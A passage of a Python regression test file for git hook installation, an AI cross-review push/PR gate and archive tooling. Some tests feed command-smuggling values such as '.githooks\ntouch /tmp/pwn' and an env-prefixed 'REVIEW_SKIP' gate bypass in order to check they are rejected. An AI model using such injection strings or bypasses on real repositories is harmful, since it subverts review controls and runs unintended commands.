 assert rc_arch31==0 and(d31/"new.txt").read_text()=="NEW_ARCHIVE\n";surviving_prec=list(tp.rglob("precious.txt"));assert surviving_prec and surviving_prec[0].read_text()=="DO_NOT_DELETE\n"
 for bad_spec in(".githooks\ntouch /tmp/pwn",".githooks\rtouch /tmp/pwn",".githooks\x00evil"):
  raised=False
  try:_wbv31._wrapper_script(pp_bin,"none",external_hooks_dir=bad_spec)
  except ValueError:raised=True
  assert raised
 bare=tp/"b31.git";repo=tp/"code"/"p31";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tp,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/"a.rs").write_text("pub fn a() {}\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");_g(real_git,repo,env,"config","--local","core.hooksPath",".githooks\necho INJECTED");r_nl_inst=_run_t([pp_bin,"install","--repo",str(repo)],env);assert r_nl_inst.returncode!=0;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");fsm_p=repo/".git/hooks"/"fsmonitor-watchman";_stub(fsm_p,"#!/bin/sh\nexit 0\n");assert "fsmonitor-watchman" in _wbv31.find_shadowed_special_local_hooks(repo);fsm_p.unlink();loc_pp=repo/".git/hooks"/"pre-push";_stub(loc_pp,"#!/bin/sh\necho ENFORCING_HOOK >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);bak_p=repo/".git/hooks"/"pre-push.wb-chained";assert bak_p.is_file();bak_p.chmod(0o644);(repo/"b.rs").write_text("pub fn b() {}\n");_gac(repo,env,"b","b.rs");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_dmg_push=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_dmg_push.returncode!=0 and "lost execute permission" in r_dmg_push.stderr;assert _run_t([pp_bin,"uninstall","--repo",str(repo)],env).returncode!=0;bak_p.chmod(0o755);_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);loc_pp.write_text("#!/bin/sh\nexit 1\n");loc_pp.chmod(0o644);assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);loc_pp.unlink(missing_ok=True);plan_f=tp/"plan31.md";plan_f.write_text("# Plan\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","plan","--goal","p","--file",str(plan_f)],dict(env,CLAUDE_SESSION_ID="s31"))
 for bad_cwd in("","   ",None):rg_empty=_run_t([rg_sh],dict(env,CLAUDE_SESSION_ID="s31"),input=json.dumps({"session_id":"s31","cwd":bad_cwd,"tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}),);assert "deny" in rg_empty.stdout
 _stub(tp/".local/bin"/"codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Fix item at x.rs:1\\n'\n");_g(real_git,repo,env,"checkout","-q","-b","feat-a","origin/main");(repo/"feat_a.rs").write_text("pub fn fa() {}\n");_gac(repo,env,"fa1","feat_a.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);notes31=tp/"notes31.md";notes31.write_text("Resolved R1 items.\n");_g(real_git,repo,env,"checkout","-q","-b","feat-b","origin/main");(repo/"feat_b.rs").write_text("pub fn fb() {}\n");_gac(repo,env,"fb1","feat_b.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes31)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-b");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","feat-a");(repo/"feat_a.rs").write_text("pub fn fa_v2() {}\n");_gac(repo,env,"fa2","feat_a.rs");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes31)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-a");assert _rc0([real_git,"-C",str(repo),"push","origin","main"],env);_g(real_git,repo,env,"checkout","-q","-b","perf-assets","origin/main");(repo/"assets").mkdir(exist_ok=True);(repo/"tools").mkdir(exist_ok=True)
 for idx_a in range(60):(repo/"assets"/f"mesh_{idx_a:02d}.glb").write_bytes(b"glTF\x00\x02\x00\x00"+bytes([idx_a]))
 for idx_t in range(15):(repo/"tools"/f"tool_{idx_t:02d}").write_text(f"#!/bin/sh\necho {idx_t}\n")
 _gac(repo,env,"many assets",".");cf_log=tp/"catfile-count.log";wrap_git_dir=tp/"count-git-bin";wrap_git_dir.mkdir();_stub(wrap_git_dir/"git",NL.join(["#!/usr/bin/env python3","import os, sys","if 'cat-file' in sys.argv:",f"    open({str(cf_log)!r}, 'a').write('1\\n')",f"os.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])","",]),);old_path31=os.environ.get("PATH","");os.environ["PATH"]=f"{wrap_git_dir}:{old_path31}"
 try:t0_rd=_time31.perf_counter();_rl,_bd,_cd,_bo,_to,tr_oid=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD");dt_rd=_time31.perf_counter()-t0_rd
 finally:os.environ["PATH"]=old_path31
 cf_spawns=len(cf_log.read_text().splitlines())if cf_log.exists()else 0;assert cf_spawns<=2;assert dt_rd<3.0 and tr_oid;(repo/"huge_dump.json").write_text('{"x": "'+("A"*200_000)+'"}\n');_gac(repo,env,"huge dump","huge_dump.json");orig_max_c=cr_mod.MAX_CHARS;cr_mod.MAX_CHARS=16_000
 try:_rl2,bd2,_cd2,_bo2,_to2,tr_oid2=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD")
 finally:cr_mod.MAX_CHARS=orig_max_c
 assert tr_oid2=="" and "INCOMPLETE PATCH COVERAGE" in bd2
def test_r32_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for sp32 in(str(REPO),str(REPO/"lib")):
  if sp32 not in _sys.path:_sys.path.insert(0,sp32)
 import wbvault as _wbvault32;import wbverify as _wbv32;env=_ec(tp);real_git=REAL_GIT;_inst_ok(env);cr_bin=_lbin(tp,"cross-review");pp_bin=_lbin(tp,"wb-git-pre-push");rg_sh=str(tp/".local/share/factorio-workbench/hooks/review-gate.sh");arch_mod=_load_script("arch_r32",REPO/"bin"/"wb-archive-lab");cr_mod=_load_script("cr_r32",REPO/"bin"/"cross-review");s32=tp/"s32-lab";s32.mkdir();(s32/"new.txt").write_text("NEW32\n");d32=tp/"vault/Plans/d32-out";d32.mkdir(parents=True);(d32/"old.txt").write_text("OLD32\n");st32_dir=tp/"st32"
 def _insert_in_displaced():stages=[p for p in(st32_dir/"archive-stage").iterdir()if ".wb-stage-" in p.name];assert len(stages)==1;(stages[0]/"concurrent_child.txt").write_text("KEEP_CHILD\n")
 import io as _io32,contextlib as _cl32;err_buf32=_io32.StringIO();old_va32,old_h32,old_st32=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(st32_dir)
 try:
  with _cl32.redirect_stderr(err_buf32):rc_a32=arch_mod.main([str(s32),str(d32),"--overwrite"],_before_cleanup_hook=_insert_in_displaced)
 finally:
  for ek,ev in(("VAULT_DIR",old_va32),("HOME",old_h32),("FACTORIO_WB_STATE",old_st32)):
   if ev is None:os.environ.pop(ek,None)
   else:os.environ[ek]=ev
 assert rc_a32==0 and(d32/"new.txt").read_text()=="NEW32\n";kept_c=list(st32_dir.rglob("concurrent_child.txt"));assert kept_c and kept_c[0].read_text()=="KEEP_CHILD\n";assert "warning:" in err_buf32.getvalue().lower();tx_h32=tp/"tx-h32";tx_e32=dict(_ec(tx_h32),WB_INSTALL_TX_ID="live-tx-32");assert _rc0([str(REPO/"install.sh")],tx_e32);pend_f32=tx_h32/".cache/factorio-workbench/install-tx/pending.json";assert pend_f32.is_file();r_overlap=_run_t([str(REPO/"install.sh")],_ec(tx_h32));assert r_overlap.returncode!=0 and pend_f32.is_file();assert _rc0([str(REPO/"install.sh"),"check"],tx_e32)and not pend_f32.exists();bare=tp/"b32.git";repo=tp/"code/p32";repo.parent.mkdir(parents=True,exist_ok=True);_init_bare(bare,env);_g(real_git,tp,env,"init","-q","-b","main",str(repo));_setup_repo_cfg(repo,bare,env);(repo/".githooks").mkdir();orig_trk_pp="#!/bin/sh\nexit 0\n";_stub(repo/".githooks/pre-push",orig_trk_pp);(repo/"cube.glb").write_bytes(b"glTF_CUBE_V1");(repo/"scene_glb_manifest.json").write_text(json.dumps({"files":["cube.glb"]})+"\n");_gac(repo,env,"init",".");_push_seed(repo,env,"main");assert _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").write_bytes(b"CORRUPTED_ON_DISK");assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").unlink();assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];ext_f32=tp/"ext_cube.glb";ext_f32.write_bytes(b"glTF_CUBE_V1");(repo/"cube.glb").symlink_to(ext_f32);assert not _wbv32.verify_committed_tree_manifests(str(repo),check_disk_hashes=True)["ok"];(repo/"cube.glb").unlink();(repo/"cube.glb").write_bytes(b"glTF_CUBE_V1");bad_ext_hd=tp/"ext_h1\next_h2";_g(real_git,repo,env,"config","--local","core.hooksPath",str(bad_ext_hd));assert _run_t([pp_bin,"install","--repo",str(repo)],env).returncode!=0;_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");bad_ghome=tp/"bad-ghome";bad_ghome.mkdir();_g(real_git,tp,dict(env,HOME=str(bad_ghome)),"config","--file",str(bad_ghome/".gitconfig"),"core.hooksPath","/tmp/gh1\n/tmp/gh2");raised_g32=False
 try:_wbv32.resolve_global_configured_hooks_dir(bad_ghome)
 except RuntimeError:raised_g32=True
 assert raised_g32;wt32=tp/"wt32-linked";_g(real_git,repo,env,"worktree","add","-q","-b","wt32-br",str(wt32),"main");_g(real_git,repo,env,"config","--local","core.hooksPath",str((repo/".githooks").resolve()));assert _rc0([pp_bin,"install","--repo",str(wt32)],env);assert(repo/".githooks/pre-push").read_text()==orig_trk_pp;assert not list((repo/".githooks").glob("pre-push.wb-chained*"));assert(repo/".git/wb-hooks/pre-push").is_file();_run_ok([pp_bin,"uninstall","--repo",str(wt32)],env,capture_output=True);_g(real_git,repo,env,"config","--local","--unset","core.hooksPath");_stub(repo/".git/hooks/pre-push","#!/bin/sh\necho BLOCK_BY_ORIG >&2\nexit 1\n");assert _rc0([pp_bin,"install","--repo",str(repo),"--preserve-local-hooks"],env);bak32=repo/".git/hooks/pre-push.wb-chained";bak32.unlink();ok_exe32=tp/"allow-push.sh";_stub(ok_exe32,"#!/bin/sh\nexit 0\n");bak32.symlink_to(ok_exe32);(repo/"c32.rs").write_text("pub fn c32() {}\n");_gac(repo,env,"c32","c32.rs");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);r_sym_bak=_run_t([real_git,"-C",str(repo),"push","origin","main"],env);assert r_sym_bak.returncode!=0 and "symlink" in r_sym_bak.stderr.lower();bak32.unlink();_stub(bak32,"#!/bin/sh\nexit 0\n");_run_ok([pp_bin,"uninstall","--repo",str(repo)],env,capture_output=True);(repo/".git/hooks/pre-push").unlink(missing_ok=True);_g(real_git,repo,env,"reset","--hard","origin/main");notes32=tp/"notes32.md";notes32.write_text("Addressed R1.\n");_g(real_git,repo,env,"checkout","-q","-b","feat-r1-bad","origin/main");(repo/"README.md").write_text("# v1\n");_gac(repo,env,"r1 bad","README.md")
 for bad_out in("No verdict header here","Verdict: ISSUES\n"):_stub(tp/".local/bin/codex",f"#!/bin/sh\ncat >/dev/null\nprintf {bad_out!r}\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env)
 _stub(tp/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Still major at a:1\\n'\n");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes32)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-r1-bad");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","feat-r1-bad");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD"],env);_g(real_git,repo,env,"reset","--hard","origin/main");(repo/"README.md").write_text("# completely unrelated feature touching README\n");_gac(repo,env,"unrelated rewrite","README.md");assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","origin/main...HEAD","--round","2","--notes",str(notes32)],env);_g(real_git,repo,env,"checkout","-q","main");_g(real_git,repo,env,"merge","--ff-only","feat-r1-bad");assert _run_t([real_git,"-C",str(repo),"push","origin","main"],env).returncode!=0;_g(real_git,repo,env,"reset","--hard","origin/main");_g(real_git,repo,env,"checkout","-q","-b","big-glbs","origin/main");big_pad=b"\x00"*(8_700_000)
 for gi in range(3):(repo/f"big_{gi}.glb").write_bytes(b"glTF\x00\x02"+bytes([gi])+big_pad)
 (repo/"extless_tool").write_text("#!/bin/sh\necho ok\n");_gac(repo,env,"big glbs",".");cf32=tp/"cf32.log";wg32=tp/"wg32";wg32.mkdir();_stub(wg32/"git",f"#!/usr/bin/env python3\nimport os, sys\nif 'cat-file' in sys.argv: open({str(cf32)!r}, 'a').write('1\\n')\nos.execv({real_git!r}, [{real_git!r}] + sys.argv[1:])\n");old_p32=os.environ.get("PATH","");os.environ["PATH"]=f"{wg32}:{old_p32}"
 try:_r32,_b32,_c32,_bo32,_to32,tr32=cr_mod.read_diff_detailed(str(repo),"origin/main...HEAD")
 finally:os.environ["PATH"]=old_p32
 assert tr32 and len(cf32.read_text().splitlines())==1;up_bare=tp/"up32.git";_init_bare(up_bare,env);_g(real_git,repo,env,"remote","add","upstream",str(up_bare));_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","upstream","main");_g(real_git,repo,env,"config","remote.upstream.gh-resolved","base");_g(real_git,repo,env,"checkout","-q","-b","fork-feat","upstream/main");(repo/"fork.rs").write_text("pub fn fk() {}\n");_gac(repo,env,"fk","fork.rs");_stub_cdx_ok(tp);assert _rc0([cr_bin,"--reviewer","codex","--kind","code","--goal","g","--repo",str(repo),"--diff","upstream/main...HEAD"],env);_g(real_git,repo,env,"config","branch.fork-feat.merge","refs/heads/custom-other");rg_custom_m=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in rg_custom_m.stdout;_g(real_git,repo,env,"config","branch.fork-feat.merge","refs/heads/main");_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","upstream","upstream/main:refs/heads/fork-feat");rg_div_up=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert "deny" in rg_div_up.stdout;_g(real_git,str(repo),dict(env,REVIEW_SKIP="seed"),"push","-q","upstream",":refs/heads/fork-feat");_push_seed(repo,env,"fork-feat");rg_pub_fork=_run_t([rg_sh],env,input=json.dumps({"session_id":"s32","cwd":str(repo),"tool_name":"Bash","tool_input":{"command":"gh pr create --base main --title t"}}));assert rg_pub_fork.stdout=="";vp32=tp/"vault32";(vp32/"Projects").mkdir(parents=True);(vp32/"Projects/T32.md").write_text("# T32\n\n## Next session (start here)\n\n### 2026-12-26\n- keep\n\n### 2026-12-20\n- arch\n");(vp32/"Projects/T32 - History.md").write_text("# T32 - History\n\n## Archived Next-Session Blocks\n\nUnparsed stray line\n```md\n### 2026-12-20\n- arch\n```\n");rc_vc32,msg_vc32=_wbvault32.compact_project(vp32,"T32");assert rc_vc32==2 and "ambig" in msg_vc32.lower()
def test_r33_reg(tmp_path:Path):
 tp=tmp_path;import sys as _sys
 for ah in(str(REPO),str(REPO/"lib")):
  if ah not in _sys.path:_sys.path.insert(0,ah)
 import install as inst_mod33;import wbvault as _wbvault33;import wbverify as _wbv33;_c=_load_script("arch_r33",REPO/"bin"/"wb-archive-lab");_t=_load_script("wbs_r33",REPO/"bin"/"wb-status");_o=os.open("/",os.O_RDONLY|getattr(os,"O_DIRECTORY",0))
 try:assert _c._is_dirfd_mount_crossing(_o,"proc")is True
 finally:os.close(_o)
 env=_ec(tp);_b=REAL_GIT;_e=tp/"code/pre-ptc-repo";_e.parent.mkdir(parents=True,exist_ok=True);_g(_b,tp,env,"init","-q","-b","main",str(_e));_stub(_e/".git/hooks/push-to-checkout","#!/bin/sh\nexit 0\n");_inst_ok(env);assert _wbv33.find_shadowed_special_local_hooks(_e)==[];assert _wbv33._is_active_managed_pre_push(_e/".git/hooks/pre-push");s33=tp/"s33-lab";s33.mkdir();(s33/"new.txt").write_text("NEW33\n");d33=tp/"vault/Plans/d33-out";(d33/"mounted_sub").mkdir(parents=True);(d33/"mounted_sub/mnt_file.txt").write_text("MOUNTED_DATA\n");ai=tp/"st33";orig_mc=_c._is_dirfd_mount_crossing;_x,aa,_y=os.environ.get("VAULT_DIR"),os.environ.get("HOME"),os.environ.get("FACTORIO_WB_STATE");os.environ["VAULT_DIR"],os.environ["HOME"],os.environ["FACTORIO_WB_STATE"]=str(tp/"vault"),str(tp),str(ai)
 try:_c._is_dirfd_mount_crossing=lambda pfd,nm,*a:(nm=="mounted_sub")or orig_mc(pfd,nm,*a);_r=_c.main([str(s33),str(d33),"--overwrite"]);assert _r==2 and(d33/"mounted_sub/mnt_file.txt").read_text()=="MOUNTED_DATA\n";active_mnt=[False];_c._is_dirfd_mount_crossing=lambda pfd,nm,*a:(active_mnt[0]and nm=="mounted_sub")or orig_mc(pfd,nm,*a);_p=_c.main([str(s33),str(d33),"--overwrite"],_before_cleanup_hook=lambda:active_mnt.__setitem__(0,True));assert _p==0;assert list(ai.rglob("mnt_file.txt"))
 finally:
  _c._is_dirfd_mount_crossing=orig_mc
  for ek,ev in(("VAULT_DIR",_x),("HOME",aa),("FACTORIO_WB_STATE",_y)):
   if ev is None:os.environ.pop(ek,None)
   else:os.environ[ek]=ev
 _l=_lbin(tp,"cross-review");af=_lbin(tp,"wb-git-pre-push");ad=str(tp/".local/share/factorio-workbench/hooks/review-gate.sh");_stub_cdx_ok(tp);aj=tp/"plan33.md";aj.write_text("# Plan\n");assert _rc0([_l,"--reviewer","codex","--kind","plan","--goal","p","--file",str(aj)],dict(env,CLAUDE_SESSION_ID="s33",ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER="antigravity"));_v=_run_t([ad],dict(env,CLAUDE_SESSION_ID="s33"),input=json.dumps({"session_id":"s33","tool_name":"Bash","tool_input":{"command":"gh pr create --title t"}}));assert "deny" in _v.stdout;_j=_run_t([ad],dict(env,ORCA_PANE_KEY="p33",WB_HOOK_ADAPTER="antigravity"),input=json.dumps({"hookEventName":"PreToolUse","conversationId":"c33","toolCall":{"name":"run_command","args":{"CommandLine":"gh pr create --title t"}}}));assert "deny" in _j.stdout;_q=tp/("d"*120)/("e"*120)/("f"*120)/("g"*120)/("h"*120);_q.mkdir(parents=True);_h=_q/"real-pre-push";_stub(_h,"#!/bin/sh\nexit 0\n");_w=tp/"hd33";_w.mkdir();(_w/"pre-push").symlink_to(_h);_i=tp/"ext-h33";_i.mkdir();_stub(_i/"pre-push","#!/bin/sh\nexit 0\n");_wbv33.install_pre_push_hook_at(_w,af,external_hooks_dir=str(_i));assert(_w/"pre-push").stat().st_size>1100;al,am=_wbv33._read_recorded_chained_kind_and_target(_w/"pre-push");assert al=="symlink" and am==str(_h);assert _wbv33._read_recorded_external_hooks_dir(_w/"pre-push")==str(_i);ak=tp/"b33.git";_d=tp/"code/p33";_init_bare(ak,env);_g(_b,tp,env,"init","-q","-b","main",str(_d));_setup_repo_cfg(_d,ak,env);(_d/"small.rs").write_text("pub fn s() {}\n");_gac(_d,env,"init",".");_push_seed(_d,env,"main");_g(_b,_d,env,"checkout","-q","-b","feat33","origin/main");(_d/"small.rs").write_text("pub fn s2() {}\n");_gac(_d,env,"s2","small.rs");_stub(tp/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: OK\\n### Major\\n- Contradictory major at small.rs:1\\n'\n");assert _rc0([_l,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_d),"--diff","origin/main...HEAD"],env);_g(_b,_d,env,"checkout","-q","main");_g(_b,_d,env,"merge","--ff-only","feat33");assert _run_t([_b,"-C",str(_d),"push","origin","main"],env).returncode!=0;_g(_b,_d,env,"reset","--hard","origin/main");_g(_b,_d,env,"checkout","-q","feat33");_stub(tp/".local/bin/codex","#!/bin/sh\ncat >/dev/null\nprintf 'Verdict: ISSUES\\n### Major\\n- Item at small.rs:1\\n'\n")
 assert _rc0([_l,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_d),"--diff","origin/main...HEAD"],env);(_d/"new_subsystem.rs").write_text("pub fn big_unreviewed_expansion() {}\n");_gac(_d,env,"expand","new_subsystem.rs");_u=tp/"notes33.md";_u.write_text("Notes.\n");assert _rc0([_l,"--reviewer","codex","--kind","code","--goal","g","--repo",str(_d),"--diff","origin/main...HEAD","--round","2","--notes",str(_u)],env);_g(_b,_d,env,"checkout","-q","main");_g(_b,_d,env,"merge","--ff-only","feat33");assert _run_t([_b,"-C",str(_d),"push","origin","main"],env).returncode!=0;_m=tp/"vault33";(_m/"Projects").mkdir(parents=True);(_m/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-26\n- newest\n\n### 2026-12-18\n- older restored\n");(_m/"Projects/Chron - History.md").write_text("# Chron - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-22\n- middle existing\n");ag,_=_wbvault33.compact_project(_m,"Chron");assert ag==0;_z=(_m/"Projects/Chron - History.md").read_text();assert _z.index("2026-12-22")<_z.index("2026-12-18");(_m/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n### 2026-12-27\n- top\n\n### 2026-12-24\n- next\n");assert _wbvault33.compact_project(_m,"Chron")[0]==0;(_m/"Projects/Chron.md").write_text("# Chron\n\n## Next session (start here)\n\n- **2026-12-28 | Bullet**\n- **2026-12-25 | Mixed bullet**\n");assert _wbvault33.compact_project(_m,"Chron")[0]==2;_s=tp/"shared33.json";_s.write_text('{"v": 1}\n');inst_mod33._ACTIVE_PRE_SNAPSHOT={str(_s):inst_mod33._snapshot_single_path(_s)};inst_mod33._ACTIVE_POST_STATES={}
 try:
  _s.write_text('{"v": 2}\n');inst_mod33._record_post_state(_s);_s.write_text('{"v": 999}\n');_k=False
  try:inst_mod33._assert_shared_config_unchanged(_s)
  except RuntimeError:_k=True
  assert _k
 finally:inst_mod33._ACTIVE_PRE_SNAPSHOT=None;inst_mod33._ACTIVE_POST_STATES=None
 _a=tp/"fake-snap";(_a/"bin").mkdir(parents=True);_f=_a/"bin/blender";_stub(_f,"#!/bin/sh\nexit 0\n")
 for ae,ver_s in(("rev1","4.3.0"),("rev2","4.4.0")):(_a/"blender"/ae/"meta").mkdir(parents=True);(_a/"blender"/ae/"meta/snap.yaml").write_text(f"name: blender\nversion: {ver_s}\n")
 _n=_a/"blender/current";_n.symlink_to(_a/"blender/rev1");ab=_t._exe_fingerprint(str(_f),snap_root=str(_a));_n.unlink();_n.symlink_to(_a/"blender/rev2");ac=_t._exe_fingerprint(str(_f),snap_root=str(_a));assert ab!=ac
def test_r34_reg(tmp_path):
 tp=tmp_path;import sys as _sys,time as _t34
 for _z in(str(REPO),str(REPO/'lib')):
  if _z not in _sys.path:_sys.path.insert(0,_z)
 import wbclean as _wbclean34;import wbvault as _wbvault34;import wbverify as _wbv34;_a=_load_script('arch_r34',REPO/'bin'/'wb-archive-lab');_e=_load_script('cr_r34',REPO/'bin'/'cross-review');_w=tp/'m34';(_w/'sub').mkdir(parents=True);(_w/'sub/f.txt').write_text('MNT\n');_q=_a._linux_statx_mnt_info;mfd=os.open(str(_w),os.O_RDONLY|getattr(os,'O_DIRECTORY',0))
 try:_a._linux_statx_mnt_info=lambda*a,**kw:(None,False);assert _a._is_dirfd_mount_crossing(mfd,'sub')is True
 finally:_a._linux_statx_mnt_info=_q;os.close(mfd)
 _x=tp/'h-rb34';_l=_ec(_x);_b=REAL_GIT;_f=_x/'code/p-rb';_f.parent.mkdir(parents=True,exist_ok=True);_g(_b,tp,_l,'init','-q','-b','main',str(_f));_stub(_f/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n');_r=_run_t([str(REPO/'install.sh'),'--check-after'],dict(_l,WB_SIMULATE_CHECK_FAIL='1'));assert _r.returncode!=0;assert not(_x/'.local/bin/wb-git-pre-push').exists();assert not(_f/'.git/hooks/pre-push').exists();assert not(_f/'.git/hooks/.wb-preserved-hookspath.json').exists();assert _run_t([_b,'-C',str(_f),'config','--local','--get','core.hooksPath'],_l).returncode!=0;assert(_f/'.git/hooks/push-to-checkout').is_file();_s=tp/'h-lk34';_m=_ec(_s);_t=_s/'code/01-ok';_u=_s/'code/02-locked'
 for pr in(_t,_u):pr.parent.mkdir(parents=True,exist_ok=True);_g(_b,tp,_m,'init','-q','-b','main',str(pr));_stub(pr/'.git/hooks/push-to-checkout','#!/bin/sh\nexit 0\n')
 (_u/'.git/config.lock').write_text('locked\n');_n=_run_t([str(REPO/'install.sh')],_m);(_u/'.git/config.lock').unlink();assert _n.returncode!=0;assert not(_s/'.gitconfig').exists()or 'hooksPath' not in(_s/'.gitconfig').read_text();assert not(_t/'.git/hooks/pre-push').exists();assert _run_t([_b,'-C',str(_t),'config','--local','--get','core.hooksPath'],_m).returncode!=0
 for _c in('Verdict: OK\n### Major\nThe installer deletes existing hooks.\n','Verdict: OK\nMajor: broken check at a.py:1\n','Verdict: OK\n**Major**\nProse finding without bullet.\n'):assert not _e._is_consistent_ok(_c);vt,hb,_=_e.evaluate_review_verdict([_e.ReviewerOutcome('codex','codex',None,'ok',_c,'',0.1)],1,'gemini');assert vt=='issues' and hb is True
 assert _e._changed_paths_for_range(str(_f),'bad_rev_1','bad_rev_2')is None;_o=tp/'vault34';(_o/'Projects').mkdir(parents=True);_h='# MixRev\n\n## Next session (start here)\n\n- **2026-12-26 | Keep bullet**\n- **2026-12-20 | Older bullet**\n';_i='# MixRev - History\n\n## Archived Next-Session Blocks\n\n### 2026-12-28 Newer subheading\n- body\n';(_o/'Projects/MixRev.md').write_text(_h);(_o/'Projects/MixRev - History.md').write_text(_i);aa,_=_wbvault34.compact_project(_o,'MixRev');assert aa==2;assert(_o/'Projects/MixRev.md').read_text()==_h and(_o/'Projects/MixRev - History.md').read_text()==_i;ab=_ec(tp/'h34');_inst_ok(ab);ac=_lbin(tp/'h34','wb-git-pre-push');_p=tp/'hd34';_p.mkdir();_j='/'.join(['seg_'+'x'*180]*12)+'/pre-push-real';(_p/'pre-push').symlink_to(_j);_d=False
 try:_wbv34.install_pre_push_hook_at(_p,ac)
 except(RuntimeError,ValueError):_d=True
 assert _d;assert(_p/'pre-push').is_symlink()and os.readlink(_p/'pre-push')==_j;assert not list(_p.glob('pre-push.wb-chained*'));_y=tp/'clean-h34';_v=_y/'.cache/factorio-workbench/install-tx';_v.mkdir(parents=True);(_v/'pending.json').write_text(json.dumps({'ts':_t34.time()-500.0,'tx_id':'old','home':str(_y)}));_wbclean34.clean_dev_caches(home_dir=_y,tmp_dir=tp/'empty-t34',dry_run=True);assert not(_v/'.tx.lock').exists();_k=_load_script('rg_r34',REPO/'hooks'/'review-gate.py');assert _k.handle({'tool':'shell','command':'GIT_CONFIG_COUNT=1 REVIEW_SKIP="x" gh pr create --title t'})is not None;assert _k.handle({'tool':'shell','command':'REVIEW_SKIP="one-line fix" gh pr create --title t'})is None

def test_r35_reg(tmp_path):
 tp=tmp_path;import io as _io,sys as _sys
 for sp35 in(str(REPO),str(REPO/'lib')):
  if sp35 not in _sys.path:_sys.path.insert(0,sp35)
